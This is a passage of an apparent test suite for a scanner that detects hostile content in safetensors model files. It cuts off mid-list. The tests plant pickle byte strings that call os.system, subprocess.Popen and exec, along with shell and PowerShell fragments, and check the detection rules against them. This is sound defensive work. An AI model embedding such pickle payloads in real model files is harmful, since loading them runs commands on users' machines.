        def bad_probe(self, fh, offset, n, _ret=ret, _label=label, **kw):
            if "script boundary" in str(kw.get("label", "")):
                self.aux_errors.append(f"{kw.get('label')}: injected {_label}")
                return _ret
            return real_tr(self, fh, offset, n, **kw)

        with budget_env("4096"), mock.patch.object(wp._ReadTracker, "read", bad_probe):
            pr = inspect_safetensors_payload(probe_path, ph, pi)
        check(
            f"boundary probe {label} read propagates auxiliary failure",
            "auxiliary read failed" in pr["detector_limits"]
            and "safetensors-payload-unavailable" in rules(pr)
            and not pr["detector_complete"],
        )

    # Non-boundary script alternatives at sampled ends are accepted like full scans.
    positive_payload = bytearray(20000)
    positive_payload[2038:2048] = b"os.system("
    positive_payload[11012:11024] = b"curl http://"
    positive_payload[2048:2049] = b"x"
    positive_payload[11024:11025] = b"x"
    positive_full = inspect(
        make(root, "sample-positive-full", "U8", [len(positive_payload)], bytes(positive_payload))
    )
    with budget_env("4096"):
        positive_sampled = inspect(
            make(
                root,
                "sample-positive-sampled",
                "U8",
                [len(positive_payload)],
                bytes(positive_payload),
            )
        )
    check(
        "non-boundary script alternatives at sampled ends match full inspection",
        script_only(positive_full) == script_only(positive_sampled)
        and len(script_only(positive_full)) >= 2,
    )

    # Multi-chunk sampled start preserves preceding printable context.
    multi_payload = bytearray(20000)
    multi_payload[9999:10000] = b"A"
    multi_payload[10000:10007] = b"sh -c x"
    multi_full = inspect(
        make(root, "sample-multi-full", "U8", [len(multi_payload)], bytes(multi_payload))
    )
    with (
        budget_env("4096"),
        mock.patch.object(wp, "CONTENT_CARRY", 1024),
        mock.patch.object(wp, "SCAN_CHUNK", 100),
    ):
        multi_sampled = inspect(
            make(root, "sample-multi-sampled", "U8", [len(multi_payload)], bytes(multi_payload))
        )
    check(
        "multi-chunk sampled start keeps preceding printable context",
        script_only(multi_full) == script_only(multi_sampled) == [],
    )

    # NEWOBJ/NEWOBJ_EX production scans are medium serialized, not critical.
    for label, newobj_bytes in (
        ("NEWOBJ", b"\x80\x04\x8c\x0asubprocess\x8c\x05Popen\x93)\x81."),
        ("NEWOBJ_EX", b"\x80\x04\x8c\x0asubprocess\x8c\x05Popen\x93)}\x92."),
    ):
        nres = inspect(make(root, f"newobj-prod-{label}", "U8", [len(newobj_bytes)], newobj_bytes))
        kind, _ev, valid, _consumed, _rej, _stop, _match = wp._classify_pickle_detail(
            newobj_bytes, 0, [200000], []
        )
        check(
            f"{label} production scan is medium serialized",
            kind == "serialized"
            and valid
            and "safetensors-payload-serialized" in rules(nres)
            and "safetensors-payload-pickle" not in rules(nres),
        )

    # Zero-argument INST/OBJ allocation is medium; argument calls stay critical.
    zinst = inspect(
        make(root, "inst-zero", "U8", [len(b"(isubprocess\nPopen\n.")], b"(isubprocess\nPopen\n.")
    )
    check(
        "zero-argument INST production scan is medium serialized",
        "safetensors-payload-serialized" in rules(zinst)
        and "safetensors-payload-pickle" not in rules(zinst),
    )
    hc_zi, dng_zi, val_zi, _ev = _pickle_analysis(
        [op("MARK"), op("INST", "subprocess Popen"), op("STOP")]
    )
    hc_zo, dng_zo, val_zo, _ev = _pickle_analysis(
        [op("MARK"), op("GLOBAL", "subprocess Popen"), op("OBJ"), op("STOP")]
    )
    check(
        "zero-argument INST/OBJ analysis is medium allocation",
        hc_zi and not dng_zi and val_zi and hc_zo and not dng_zo and val_zo,
    )

    # Competing alternatives across a sampled endpoint resume at start+1.
    comp_payload = bytearray(20000)
    comp_payload[2035:2048] = b"curl /bin/sh "
    comp_payload[2048:2068] = b"https://example.org/"
    comp_full = inspect(
        make(root, "compete-end-full", "U8", [len(comp_payload)], bytes(comp_payload))
    )
    with budget_env("4096"):
        comp_sampled = inspect(
            make(root, "compete-end-sampled", "U8", [len(comp_payload)], bytes(comp_payload))
        )
    check(
        "competing script alternatives across sampled endpoint still report contained signature",
        script_only(comp_full) != []
        and any("/bin/sh" in d for _r, _s, d in script_only(comp_sampled)),
    )

    # Lane windows carry signatures and preceding context across LANE_SOURCE_BYTES.
    lane_span = bytearray(4 * (8192 + 10))
    for idx, ch in enumerate(b"sh -c x", start=8189):
        lane_span[4 * idx] = ch
    lane_span_res = inspect(
        make(root, "lane-span-positive", "F32", [len(lane_span) // 4], bytes(lane_span))
    )
    check(
        "script straddling adjacent lane windows is detected",
        "safetensors-payload-script" in rules(lane_span_res),
    )
    lane_cont = bytearray(4 * (8192 + 10))
    lane_cont[4 * 8191] = ord("A")
    for idx, ch in enumerate(b"sh -c x", start=8192):
        lane_cont[4 * idx] = ch
    lane_cont_res = inspect(
        make(root, "lane-continuation-negative", "F32", [len(lane_cont) // 4], bytes(lane_cont))
    )
    check(
        "printable lane continuation at window start is not an anchored script",
        "safetensors-payload-script" not in rules(lane_cont_res),
    )

    # Empty-argument dangerous REDUCE is medium; argument call remains critical.
    empty_reduce = b"\x80\x04\x8c\x02os\x8c\x06system\x93)R."
    arg_reduce = b"\x80\x04\x8c\x02os\x8c\x06system\x93\x8c\x04echo\x85R."
    empty_res = inspect(make(root, "empty-reduce", "U8", [len(empty_reduce)], empty_reduce))
    arg_res = inspect(make(root, "arg-reduce", "U8", [len(arg_reduce)], arg_reduce))
    check(
        "empty-argument dangerous REDUCE is medium, argument call critical",
        "safetensors-payload-serialized" in rules(empty_res)
        and "safetensors-payload-pickle" not in rules(empty_res)
        and "safetensors-payload-pickle" in rules(arg_res),
    )

    # Same-start competing script alternatives at sampled endpoints remain detected.
    ps_payload = bytearray(20000)
    ps_payload[2034:2048] = b"powershell -c "
    ps_payload[2048:2053] = b"-enc "
    ps_full = inspect(make(root, "ps-same-start-full", "U8", [len(ps_payload)], bytes(ps_payload)))
    with budget_env("4096"):
        ps_sampled = inspect(
            make(root, "ps-same-start-sampled", "U8", [len(ps_payload)], bytes(ps_payload))
        )
    check(
        "same-start competing powershell alternative survives sampled endpoint",
        script_only(ps_full) != []
        and any("powershell" in d for _r, _s, d in script_only(ps_sampled)),
    )

    # Exact LANE_SOURCE_BYTES multiple finalizes deferred lane scripts.
    lane_exact = bytearray(4 * 8192)
    for idx, ch in enumerate(b"sh -c x", start=8185):
        lane_exact[4 * idx] = ch
    lane_exact_res = inspect(
        make(root, "lane-exact-multiple", "F32", [len(lane_exact) // 4], bytes(lane_exact))
    )
    check(
        "lane stream at exact source-window multiple finalizes endpoint script",
        "safetensors-payload-script" in rules(lane_exact_res),
    )

    # An evicted incomplete lane decoy must release its frontier for later streams.
    lane_evict = bytearray(4 * 50000)
    decoy = b"\x80\x04\x8e" + struct.pack("<Q", 1 << 30)
    for idx, ch in enumerate(decoy):
        lane_evict[4 * (100 + idx)] = ch
    for idx, ch in enumerate(inner_bin):
        lane_evict[4 * (140 + idx)] = ch
    lane_evict_res = inspect(
        make(root, "lane-decoy-evict", "F32", [len(lane_evict) // 4], bytes(lane_evict))
    )
    lane_evict_p0 = bytearray(4 * 50000)
    for idx, ch in enumerate(decoy):
        lane_evict_p0[4 * (100 + idx)] = ch
    p0_inner = b"cos\nsystem\n(S'echo'\ntR."
    for idx, ch in enumerate(p0_inner):
        lane_evict_p0[4 * (140 + idx)] = ch
    lane_evict_p0_res = inspect(
        make(root, "lane-decoy-evict-p0", "F32", [len(lane_evict_p0) // 4], bytes(lane_evict_p0))
    )
    check(
        "evicted lane decoy releases frontier for later binary and protocol-0 pickles",
        "safetensors-payload-pickle" in rules(lane_evict_res)
        and "safetensors-payload-pickle" in rules(lane_evict_p0_res)
        and "pickle input truncated" in lane_evict_res["detector_limits"]
        and "pickle input truncated" in lane_evict_p0_res["detector_limits"],
    )

    # Intact incompressible gzip/XZ in a lane still report archive and nested script.
    lane_comp = bytearray(4 * 80000)
    lane_gz = gzip.compress(b"sh -c id " * 10 + random.Random(6).randbytes(70000))
    lane_xz = lzma.compress(b"sh -c id " * 10 + random.Random(7).randbytes(70000))
    for idx, ch in enumerate(lane_gz):
        lane_comp[4 * (100 + idx)] = ch
    lane_gz_res = inspect(
        make(root, "lane-gzip-input-limited", "F32", [len(lane_comp) // 4], bytes(lane_comp))
    )
    lane_comp_xz = bytearray(4 * 80000)
    for idx, ch in enumerate(lane_xz):
        lane_comp_xz[4 * (100 + idx)] = ch
    lane_xz_res = inspect(
        make(root, "lane-xz-input-limited", "F32", [len(lane_comp_xz) // 4], bytes(lane_comp_xz))
    )
    check(
        "intact lane gzip/XZ over carry reports archive and nested script",
        "safetensors-payload-archive" in rules(lane_gz_res)
        and "safetensors-payload-script" in rules(lane_gz_res)
        and "safetensors-payload-archive" in rules(lane_xz_res)
        and "safetensors-payload-script" in rules(lane_xz_res),
    )

    # Evicted incomplete lane pickles keep recognized call evidence.
    def p4_str_l(v):
        return b"\x8c" + bytes([len(v)]) + v.encode()

    call_bin = (
        b"\x80\x04" + p4_str_l("os") + p4_str_l("system") + b"\x93" + p4_str_l("echo") + b"\x85R0"
    )
    bin_pad = call_bin + b"\x8e" + struct.pack("<Q", 45000) + b"a" * 45000 + b"0."
    p0_pad = b"cos\nsystem\n(S'echo'\ntR0" + b"S'" + b"a" * 45000 + b"'\n0."
    for label, stream in (("bin", bin_pad), ("p0", p0_pad)):
        lane_pad = bytearray(4 * 60000)
        for idx, ch in enumerate(stream):
            lane_pad[4 * (100 + idx)] = ch
        pad_res = inspect(
            make(root, f"lane-evict-call-{label}", "F32", [len(lane_pad) // 4], bytes(lane_pad))
        )
        check(
            f"evicted incomplete {label} lane pickle keeps call evidence",
            "safetensors-payload-serialized" in rules(pad_res),
        )

    # Early and spanning binary signatures survive long lane streams.
    lane_long = bytearray(4 * 20000)
    elf_bytes = elf64()
    for idx, ch in enumerate(elf_bytes):
        lane_long[4 * idx] = ch
    for idx, ch in enumerate(inner_bin, start=8190):
        lane_long[4 * idx] = ch
    lane_long_res = inspect(
        make(root, "lane-long-binaries", "F32", [len(lane_long) // 4], bytes(lane_long))
    )
    check(
        "early ELF and boundary-spanning pickle detected in long lane stream",
        "safetensors-payload-executable" in rules(lane_long_res)
        and "safetensors-payload-pickle" in rules(lane_long_res),
    )

    # Per-lane pickle ownership does not suppress another lane at same offset.
    import pickle as _pickle

    benign_pickle = _pickle.dumps({"a": 1}, protocol=4)
    lane_own = bytearray(4 * max(len(benign_pickle), len(inner_bin)))
    for idx, ch in enumerate(benign_pickle):
        lane_own[4 * idx] = ch
    for idx, ch in enumerate(inner_bin):
        lane_own[4 * idx + 1] = ch
    lane_own_res = inspect(
        make(root, "lane-ownership-independent", "F32", [len(lane_own) // 4], bytes(lane_own))
    )
    check(
        "lane-local pickle ownership does not suppress independent lane",
        "safetensors-payload-pickle" in rules(lane_own_res),
    )

    # Mandatory argument counts and unreachable tails across REDUCE/INST/OBJ.
    def call_ops(module, symbol, args):
        out = [
            op("PROTO", 4, 0),
            op("SHORT_BINUNICODE", module),
            op("SHORT_BINUNICODE", symbol),
            op("STACK_GLOBAL"),
        ]
        if len(args) == 0:
            out.append(op("EMPTY_TUPLE"))
        elif len(args) == 1:
            out.extend(args)
            out.append(op("TUPLE1"))
        elif len(args) == 2:
            out.extend(args)
            out.append(op("TUPLE2"))
        elif len(args) == 3:
            out.extend(args)
            out.append(op("TUPLE3"))
        else:
            out.append(op("MARK"))
            out.extend(args)
            out.append(op("TUPLE"))
        out.extend([op("REDUCE")])
        return out

    iarg = op("INT", 1)
    barg = op("BINBYTES", b"x")
    sarg = op("SHORT_BINUNICODE", "s")
    none = op("NONE")
    flt = op("FLOAT", 1.5)
    etup = op("EMPTY_TUPLE")
    edict = op("EMPTY_DICT")

    def call_raw(module, symbol, arg_stack, tuple_op):
        return [
            op("PROTO", 4, 0),
            op("SHORT_BINUNICODE", module),
            op("SHORT_BINUNICODE", symbol),
            op("STACK_GLOBAL"),
            *arg_stack,
            tuple_op,
            op("REDUCE"),
            op("STOP"),
        ]

    arity_cases = [
        ("os.kill", [iarg], op("TUPLE1"), False),
        ("os.kill", [iarg, iarg], op("TUPLE2"), True),
        ("os.kill", [sarg, sarg], op("TUPLE2"), False),
        ("os.kill", [none, none], op("TUPLE2"), False),
        ("os.kill", [flt, flt], op("TUPLE2"), False),
        ("os.write", [iarg], op("TUPLE1"), False),
        ("os.write", [iarg, barg], op("TUPLE2"), True),
        ("os.chown", [sarg, iarg], op("TUPLE2"), False),
        ("os.chown", [sarg, iarg, iarg], op("TUPLE3"), True),
        ("os.execve", [sarg, etup], op("TUPLE2"), False),
        ("os.execve", [sarg, sarg, op("TUPLE1"), edict], op("TUPLE3"), True),
        ("os.execve", [sarg, none, op("TUPLE1"), edict], op("TUPLE3"), False),
        ("os.open", [sarg], op("TUPLE1"), False),
        ("os.open", [sarg, iarg], op("TUPLE2"), True),
        ("os.putenv", [sarg], op("TUPLE1"), False),
        ("os.putenv", [sarg, sarg], op("TUPLE2"), True),
        ("os.execvpe", [sarg, etup], op("TUPLE2"), False),
        ("os.execvpe", [sarg, sarg, op("TUPLE1"), edict], op("TUPLE3"), True),
        ("os.spawnv", [iarg, sarg], op("TUPLE2"), False),
        ("os.spawnv", [iarg, sarg, sarg, op("TUPLE1")], op("TUPLE3"), True),
        ("os.spawnve", [iarg, sarg, none, op("TUPLE1")], op("TUPLE3"), False),
        ("os.spawnve", [op("MARK"), iarg, sarg, sarg, op("TUPLE1"), edict], op("TUPLE"), True),
        ("os.spawnvp", [iarg, sarg], op("TUPLE2"), False),
        ("os.spawnvp", [iarg, sarg, sarg, op("TUPLE1")], op("TUPLE3"), True),
        ("os.spawnvpe", [iarg, sarg, none, op("TUPLE1")], op("TUPLE3"), False),
        ("os.spawnvpe", [op("MARK"), iarg, sarg, sarg, op("TUPLE1"), edict], op("TUPLE"), True),
        ("os.system", [sarg, sarg], op("TUPLE2"), False),
        ("os.system", [sarg], op("TUPLE1"), True),
        ("socket.fromfd", [iarg, iarg], op("TUPLE2"), False),
        ("socket.fromfd", [iarg, iarg, iarg], op("TUPLE3"), True),
        ("socket.fromfd", [op("MARK"), iarg, iarg, iarg, iarg], op("TUPLE"), True),
        ("builtins.eval", [sarg, edict, edict], op("TUPLE3"), True),
        ("builtins.eval", [none], op("TUPLE1"), False),
        ("builtins.exec", [sarg, edict, edict], op("TUPLE3"), True),
        ("builtins.exec", [none], op("TUPLE1"), False),
        ("builtins.delattr", [sarg, sarg], op("TUPLE2"), True),
        ("builtins.len", [], op("EMPTY_TUPLE"), False),
        ("builtins.len", [none], op("TUPLE1"), False),
        ("os.spawnl", [iarg, sarg], op("TUPLE2"), False),
        ("os.spawnl", [iarg, sarg, sarg], op("TUPLE3"), True),
        ("os.spawnl", [iarg, sarg, none], op("TUPLE3"), False),
        ("os.spawnle", [iarg, sarg, edict], op("TUPLE3"), False),
        ("os.spawnle", [op("MARK"), iarg, sarg, sarg, edict], op("TUPLE"), True),
        ("os.spawnlpe", [iarg, sarg, edict], op("TUPLE3"), False),
        ("os.spawnlpe", [op("MARK"), iarg, sarg, sarg, edict], op("TUPLE"), True),
        ("os.execle", [sarg, edict], op("TUPLE2"), False),
        ("os.execle", [sarg, sarg, edict], op("TUPLE3"), True),
        ("builtins.abs", [none], op("TUPLE1"), False),
        ("builtins.eval", [op("BYTEARRAY8"), edict, edict], op("TUPLE3"), True),
        ("builtins.exec", [op("BYTEARRAY8"), edict, edict], op("TUPLE3"), True),
        ("os.fdopen", [iarg, sarg, iarg], op("TUPLE3"), True),
        ("os.dup2", [iarg, iarg, iarg], op("TUPLE3"), True),
        ("os.chmod", [iarg, iarg], op("TUPLE2"), True),
        ("os.chown", [iarg, iarg, iarg], op("TUPLE3"), True),
        ("os.execve", [iarg, sarg, op("TUPLE1"), edict], op("TUPLE3"), True),
        ("os.truncate", [iarg, iarg], op("TUPLE2"), True),
        ("os.truncate", [sarg, iarg], op("TUPLE2"), True),
    ]
    arity_ok = True
    for target, arg_stack, tuple_op, expected_dangerous in arity_cases:
        mod, sym = target.split(".", 1)
        hc, dng, val, _ev = _pickle_analysis(call_raw(mod, sym, arg_stack, tuple_op))
        if expected_dangerous:
            if not (hc and dng and val):
                arity_ok = False
        elif not (hc and not dng and not val):
            arity_ok = False
    check("mandatory argument counts and types classify correctly", arity_ok)

    unreachable_tail = [
        op("PROTO", 4, 0),
        op("SHORT_BINUNICODE", "os"),
        op("SHORT_BINUNICODE", "system"),
        op("STACK_GLOBAL"),
        op("EMPTY_TUPLE"),
        op("REDUCE"),
        op("POP"),
    ] + tail
    hc_u, dng_u, val_u, _ev = _pickle_analysis(unreachable_tail)
    inst_bad_tail = [
        op("PROTO", 4, 0),
        op("MARK"),
        op("SHORT_BINUNICODE", "1"),
        op("INST", "os kill"),
        op("POP"),
    ] + tail
    hc_i, dng_i, val_i, _ev = _pickle_analysis(inst_bad_tail)
    obj_bad_tail = [
        op("PROTO", 4, 0),
        op("MARK"),
        op("GLOBAL", "os kill"),
        op("SHORT_BINUNICODE", "1"),
        op("OBJ"),
        op("POP"),
    ] + tail
    hc_o, dng_o, val_o, _ev = _pickle_analysis(obj_bad_tail)
    check(
        "under-arity impossible calls block unreachable critical tails",
        not dng_u and not val_u and not dng_i and not val_i and not dng_o and not val_o,
    )

    # Production under-arity/type-incompatible calls are medium; valid arity critical.
    kill_one = b"\x80\x04\x8c\x02os\x8c\x04kill\x93\x8c\x011\x85R."
    kill_badtype = b"\x80\x04\x8c\x02os\x8c\x04kill\x93\x8c\x011\x8c\x012\x86R."
    kill_two = b"\x80\x04\x8c\x02os\x8c\x04kill\x93K\x01K\x01\x86R."
    ko_res = inspect(make(root, "kill-one", "U8", [len(kill_one)], kill_one))
    kb_res = inspect(make(root, "kill-badtype", "U8", [len(kill_badtype)], kill_badtype))
    kt_res = inspect(make(root, "kill-two", "U8", [len(kill_two)], kill_two))
    check(
        "production under-arity/type os.kill is medium, valid arity critical",
        "safetensors-payload-serialized" in rules(ko_res)
        and "safetensors-payload-pickle" not in rules(ko_res)
        and "safetensors-payload-serialized" in rules(kb_res)
        and "safetensors-payload-pickle" not in rules(kb_res)
        and "safetensors-payload-pickle" in rules(kt_res),
    )

    # Production impossible call blocks a later dangerous tail in one stream.
    def p4_str(v):
        b = v.encode()
        return b"\x8c" + bytes([len(b)]) + b

    under_then_danger = (
        b"\x80\x04"
        + p4_str("os")
        + p4_str("system")
        + b"\x93)R0"
        + p4_str("os")
        + p4_str("system")
        + b"\x93"
        + p4_str("echo")
        + b"\x85R."
    )
    ut_res = inspect(
        make(root, "unreachable-tail-prod", "U8", [len(under_then_danger)], under_then_danger)
    )
    check(
        "production impossible call blocks later dangerous tail",
        "safetensors-payload-serialized" in rules(ut_res)
        and "safetensors-payload-pickle" not in rules(ut_res),
    )

    # Same-start powershell alternative at endpoint followed by a word character.
    ps2 = bytearray(20000)
    ps2[2030:2048] = b"powershell -c -enc"
    ps2[2048:2049] = b"X"
    ps2_full = inspect(make(root, "ps-end-full", "U8", [len(ps2)], bytes(ps2)))
    with budget_env("4096"):
        ps2_sampled = inspect(make(root, "ps-end-sampled", "U8", [len(ps2)], bytes(ps2)))
    check(
        "powershell endpoint replacement match accepted at shorter same-start alternative",
        script_only(ps2_full) != []
        and any("powershell" in d for _r, _s, d in script_only(ps2_sampled)),
    )

    # Lane signature needing >4 KiB forward context retries until complete.
    elf_long = bytearray(64)
    elf_long[0:7] = b"\x7fELF\x02\x01\x01"
    struct.pack_into("<HHI", elf_long, 16, 2, 0x3E, 1)
    struct.pack_into("<Q", elf_long, 32, 6000)
    struct.pack_into("<HHH", elf_long, 52, 64, 56, 1)
    lane_elf = bytearray(4 * 10000)
    for idx, ch in enumerate(elf_long):
        lane_elf[4 * (3000 + idx)] = ch
    # program header at lane offset 3000+6000 = 9000 (56 zero bytes)
    lane_elf_res = inspect(
        make(root, "lane-elf-forward-context", "F32", [len(lane_elf) // 4], bytes(lane_elf))
    )
    check(
        "lane ELF needing >4KiB forward context is retried and detected",
        "safetensors-payload-executable" in rules(lane_elf_res),
    )

    # Lane finalization does not recharge previously validated candidates.
    lane_count_payload = bytearray(4 * 8192)
    elf_short = elf64()
    for idx, ch in enumerate(elf_short):
        lane_count_payload[4 * idx] = ch
    real_velf = wp._validate_elf
    velf_calls = {"n": 0}

    def counting_velf(*args, **kwargs):
        velf_calls["n"] += 1
        return real_velf(*args, **kwargs)

    try:
        wp._validate_elf = counting_velf
        lane_count_res = inspect(
            make(
                root,
                "lane-finalize-count",
                "F32",
                [len(lane_count_payload) // 4],
                bytes(lane_count_payload),
            )
        )
    finally:
        wp._validate_elf = real_velf
    check(
        "lane finalization validates prior ELF only once",
        "safetensors-payload-executable" in rules(lane_count_res) and velf_calls["n"] == 1,
    )

    # Lane endpoint physical context prevents false positives and preserves valid matches.
    lane_word = bytearray(4 * 8193)
    for idx, ch in enumerate(b"sh -c", start=8187):
        lane_word[4 * idx] = ch
    lane_word[4 * 8192] = ord("x")
    lane_word_res = inspect(
        make(root, "lane-word-end-negative", "F32", [len(lane_word) // 4], bytes(lane_word))
    )
    lane_nb = bytearray(4 * 8193)
    for idx, ch in enumerate(b"os.system(", start=8182):
        lane_nb[4 * idx] = ch
    lane_nb[4 * 8192] = ord("x")
    lane_nb_res = inspect(
        make(root, "lane-nonboundary-end-positive", "F32", [len(lane_nb) // 4], bytes(lane_nb))
    )
    check(
        "lane endpoint context suppresses word-boundary false positive and keeps valid match",
        "safetensors-payload-script" not in rules(lane_word_res)
        and "safetensors-payload-script" in rules(lane_nb_res),
    )

    # Polyglot tail runs once per file, including empty plans.
    def build_multi(n_tensors):
        payload_len = 100000
        hdr = {"__metadata__": {"format": "pt"}}
        if n_tensors == 1:
            hdr["w"] = {"dtype": "U8", "shape": [payload_len], "data_offsets": [0, payload_len]}
        else:
            per = payload_len // n_tensors
            for i in range(n_tensors):
                end = (i + 1) * per if i < n_tensors - 1 else payload_len
                hdr[f"w{i}"] = {
                    "dtype": "U8",
                    "shape": [end - i * per],
                    "data_offsets": [i * per, end],
                }
        raw = json.dumps(hdr).encode()
        path = root / f"multi-{n_tensors}.safetensors"
        path.write_bytes(struct.pack("<Q", len(raw)) + raw + b"\0" * payload_len)
        h, i = read_safetensors(path)
        return inspect_safetensors_payload(path, h, i)

    one_res = build_multi(1)
    three_res = build_multi(3)
    check(
        "file-level polyglot tail runs once regardless of tensor count",
        one_res["aux_bytes"] == three_res["aux_bytes"] and one_res["aux_bytes"] < 200000,
    )
    empty_path = make(root, "empty-polyglot", "U8", [100], b"\0" * 100)
    eh2, ei2 = read_safetensors(empty_path)
    real_alloc_e = wp._allocated_ranges
    real_poly = wp._polyglot_tail
    poly_calls = {"n": 0}

    def counting_poly(*args, **kwargs):
        poly_calls["n"] += 1
        return real_poly(*args, **kwargs)

    try:
        wp._allocated_ranges = lambda fh, start, size: ([], "ok")
        wp._polyglot_tail = counting_poly
        empty_poly_res = inspect_safetensors_payload(empty_path, eh2, ei2)
    finally:
        wp._allocated_ranges = real_alloc_e
        wp._polyglot_tail = real_poly
    check(
        "empty inspection plan still runs file-level polyglot tail once",
        poly_calls["n"] == 1 and not empty_poly_res["complete"],
    )

    # Production under-arity/type-incompatible signatures are medium serialized.
    def p4_call_bytes(module, symbol, arg_bytes, tuple_op):
        mb = module.encode()
        sb = symbol.encode()
        return (
            b"\x80\x04"
            + b"\x8c"
            + bytes([len(mb)])
            + mb
            + b"\x8c"
            + bytes([len(sb)])
            + sb
            + b"\x93"
            + arg_bytes
            + tuple_op
            + b"R."
        )

    s_op = p4_str("s")
    i_op = b"K\x01"
    bad_sigs = [
        ("os", "system", s_op + s_op, b"\x86"),
        ("os", "open", s_op, b"\x85"),
        ("os", "putenv", s_op, b"\x85"),
        ("os", "execvpe", s_op + b")", b"\x86"),
        ("os", "spawnv", i_op + s_op, b"\x86"),
        ("os", "spawnve", i_op + s_op + b")", b"\x87"),
        ("os", "spawnvp", i_op + s_op, b"\x86"),
        ("os", "spawnvpe", i_op + s_op + b")", b"\x87"),
        ("os", "kill", s_op + s_op, b"\x86"),
    ]
    sig_ok = True
    for mod, sym, arg_bytes, tuple_op in bad_sigs:
        data = p4_call_bytes(mod, sym, arg_bytes, tuple_op)
        res = inspect(make(root, f"bad-sig-{sym}", "U8", [len(data)], data))
        if "safetensors-payload-pickle" in rules(res):
            sig_ok = False
        if "safetensors-payload-serialized" not in rules(res):
            # Some under-arity streams may be rejected before STOP but remain medium
            sig_ok = False
    check("production under-arity/type-incompatible signatures are medium serialized", sig_ok)

    # Sampled lane boundaries with restricted budget do not manufacture script findings.
    lane_sample = bytearray(4 * 20000)
    lane_plan = wp._partial_plan(
        [{"name": "w", "dtype": "F32", "shape": [20000], "start": 0, "end": len(lane_sample)}],
        4096,
    )
    head_seg = lane_plan[0][1][0]
    mid_seg = lane_plan[0][1][1]
    head_end = head_seg[1]
    mid_start = mid_seg[0]
    for j, ch in enumerate(b"sh -c"):
        lane_sample[head_end - 4 * len(b"sh -c") + 4 * j] = ch
    lane_sample[head_end] = ord("x")
    lane_sample[mid_start - 4] = ord("A")
    for j, ch in enumerate(b"sh -c x"):
        lane_sample[mid_start + 4 * j] = ch
    lane_sample_full = inspect(
        make(root, "lane-sample-boundary-full", "F32", [20000], bytes(lane_sample))
    )
    with budget_env("4096"):
        lane_sample_res = inspect(
            make(root, "lane-sample-boundary-sampled", "F32", [20000], bytes(lane_sample))
        )
    check(
        "sampled lane boundaries do not manufacture script findings",
        script_only(lane_sample_full) == script_only(lane_sample_res) == [],
    )

    # Rejected ELF and malformed pickle are validated once across lane windows.
    bad_lane = bytearray(4 * 20000)
    for idx, ch in enumerate(b"\x7fELF\x09" + b"\0" * 59):
        bad_lane[4 * idx] = ch
    real_velf2 = wp._validate_elf
    velf_calls2 = {"n": 0}

    def counting_velf2(*args, **kwargs):
        velf_calls2["n"] += 1
        return real_velf2(*args, **kwargs)

    try:
        wp._validate_elf = counting_velf2
        bad_lane_res = inspect(
            make(root, "lane-rejected-elf-count", "F32", [20000], bytes(bad_lane))
        )
    finally:
        wp._validate_elf = real_velf2
    bad_pk = bytearray(4 * 20000)
    for idx, ch in enumerate(b"\x80\x04\xff"):
        bad_pk[4 * idx] = ch
    real_classify = wp._classify_pickle_detail
    class_calls = {"n": 0}

    def counting_classify(*args, **kwargs):
        class_calls["n"] += 1
        return real_classify(*args, **kwargs)

    try:
        wp._classify_pickle_detail = counting_classify
        bad_pk_res = inspect(
            make(root, "lane-rejected-pickle-count", "F32", [20000], bytes(bad_pk))
        )
    finally:
        wp._classify_pickle_detail = real_classify
    check(
        "rejected ELF and malformed pickle charged once across lane windows",
        velf_calls2["n"] == 1 and class_calls["n"] == 1,
    )

    # Protocol-0 call split immediately before STOP is retried to critical.
    p0 = b"cos\nsystem\n(S'echo'\ntR"
    p0_lane = bytearray(4 * 8193)
    p0_start = 8192 - len(p0)
    for j, ch in enumerate(p0):
        p0_lane[4 * (p0_start + j)] = ch
    p0_lane[4 * 8192] = ord(".")
    p0_lane_res = inspect(
        make(root, "lane-p0-split-stop", "F32", [len(p0_lane) // 4], bytes(p0_lane))
    )
    check(
        "protocol-0 lane call split before STOP reaches critical",
        "safetensors-payload-pickle" in rules(p0_lane_res),
    )

    # Long-lane ELF retry leaves no stale truncation limit; compressed span detects content.
    check(
        "long-lane ELF retry leaves no stale truncation limit",
        "ELF validation window truncated" not in lane_elf_res["detector_limits"],
    )
    comp_span = gzip.compress(b"sh -c x " * 20)
    comp_lane = bytearray(4 * (8180 + len(comp_span) + 16))
    for j, ch in enumerate(comp_span):
        comp_lane[4 * (8180 + j)] = ch
    comp_lane_res = inspect(
        make(root, "lane-gzip-span", "F32", [len(comp_lane) // 4], bytes(comp_lane))
    )
    check(
        "gzip stream spanning lane windows is decoded and scanned",
        "safetensors-payload-archive" in rules(comp_lane_res)
        and "safetensors-payload-script" in rules(comp_lane_res),
    )

    # Additional pickle semantic regressions: None/float, empty vectors, legal arities, len tail.
    none_op = b"N"
    float_op = b"G" + struct.pack(">d", 1.5)
    more_bad = [
        ("os", "kill", none_op + none_op, b"\x86"),
        ("os", "kill", float_op + float_op, b"\x86"),
        ("os", "execve", s_op + b")" + b"}", b"\x87"),
    ]
    for mod, sym, arg_bytes, tuple_op in more_bad:
        data = p4_call_bytes(mod, sym, arg_bytes, tuple_op)
        res = inspect(make(root, f"more-bad-{sym}-{len(arg_bytes)}", "U8", [len(data)], data))
        check(
            f"production impossible {mod}.{sym} is medium serialized",
            "safetensors-payload-serialized" in rules(res)
            and "safetensors-payload-pickle" not in rules(res),
        )
    more_good = [
        ("builtins", "eval", s_op + b"}" + b"}", b"\x87"),
        ("builtins", "exec", s_op + b"}" + b"}", b"\x87"),
        ("os", "execve", s_op + b"(" + s_op + b"t}", b"\x87"),
        ("socket", "fromfd", b"(" + i_op * 4, b"t"),
    ]
    direct_exec_bytearray = (
        b"\x80\x04"
        + p4_str("builtins")
        + p4_str("exec")
        + b"\x93"
        + b"\x96"
        + struct.pack("<Q", 3)
        + b"x=1"
        + b"}}\x87R."
    )
    direct_exec_res = inspect(
        make(
            root, "direct-exec-bytearray", "U8", [len(direct_exec_bytearray)], direct_exec_bytearray
        )
    )
    check(
        "direct exec(bytearray) is critical",
        "safetensors-payload-pickle" in rules(direct_exec_res),
    )
    legal_tail_ok = True
    legal_tail_cases = [
        ("abs-float", "builtins", "abs", b"G" + struct.pack(">d", 1.5) + b"\x85"),
        ("fdopen-3", "os", "fdopen", i_op + s_op + i_op + b"\x87"),
        ("dup2-3", "os", "dup2", i_op + i_op + i_op + b"\x87"),
        ("chmod-fd", "os", "chmod", i_op + i_op + b"\x86"),
        ("chown-fd", "os", "chown", i_op + i_op + i_op + b"\x87"),
        ("execve-fd", "os", "execve", i_op + s_op + b"\x85}" + b"\x87"),
        (
            "exec-bytearray",
            "builtins",
            "exec",
            b"\x96" + struct.pack("<Q", 3) + b"x=1" + b"}}\x87",
